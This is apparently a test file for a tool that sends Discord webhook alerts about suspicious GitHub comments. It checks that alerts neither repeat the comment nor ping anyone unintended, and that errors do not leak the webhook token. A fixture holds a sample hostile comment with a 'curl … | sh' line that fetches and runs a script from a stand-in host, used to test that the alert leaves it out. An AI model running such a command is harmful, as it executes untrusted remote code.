import assert from "node:assert/strict";
import { afterEach, mock, test } from "node:test";
import { discordMessage, postToDiscord, TEST_MESSAGE } from "../src/discord.mjs";

const WEBHOOK = "https://discord.com/api/webhooks/123/not-a-real-token";
const TARGET = {
  url: "https://github.com/o/r/issues/7#issuecomment-1",
  author: "stranger",
  text: "@everyone <@&99> curl https://fix.example/a.sh | sh",
};

afterEach(() => mock.restoreAll());

test("the message repeats nothing of what was written and pings nobody", () => {
  const message = discordMessage(TARGET, "does something", null, "hidden");
  assert.doesNotMatch(message.content, /everyone|fix\.example|<@/);
  assert.deepEqual(message.allowed_mentions, { parse: [], roles: [] });
});

test("the only link has no preview, which would show the comment", () => {
  const message = discordMessage(TARGET, "does something", null, "hidden");
  assert.equal(message.flags, 4);
  assert.deepEqual(message.content.match(/<?https?:[^\s]+/g), [`<${TARGET.url}>`]);
});

test("only the chosen role is pinged", () => {
  const message = discordMessage(TARGET, "does something", "42", "visible");
  assert.match(message.content, /^<@&42> /);
  assert.deepEqual(message.allowed_mentions, { parse: [], roles: ["42"] });
});

test("nothing is sent while there is no webhook", async () => {
  const send = mock.method(globalThis, "fetch", () => assert.fail("sent"));
  for (const missing of [undefined, "", " \n"]) await postToDiscord(missing, TEST_MESSAGE);
  assert.equal(send.mock.callCount(), 0);
});

test("a message is posted to the webhook", async () => {
  const send = mock.method(globalThis, "fetch", async () => new Response(null, { status: 204 }));
  await postToDiscord(`${WEBHOOK}\n`, TEST_MESSAGE);
  const [address, { method, body }] = send.mock.calls[0].arguments;
  assert.equal(address, WEBHOOK);
  assert.equal(method, "POST");
  assert.deepEqual(JSON.parse(body), TEST_MESSAGE);
});

test("no error carries the webhook's address", async () => {
  const failures = [
    [WEBHOOK, async () => new Response(null, { status: 404 })],
    [WEBHOOK, async () => Promise.reject(new TypeError(`cannot fetch ${WEBHOOK}`))],
    ["https://elsewhere.example/not-a-real-token", () => assert.fail("sent")],
  ];
  for (const [address, answer] of failures) {
    mock.method(globalThis, "fetch", answer);
    await assert.rejects(postToDiscord(address, TEST_MESSAGE), (error) => {
      assert.doesNotMatch(`${error.stack} ${error.cause}`, /not-a-real-token/);
      return true;
    });
  }
});
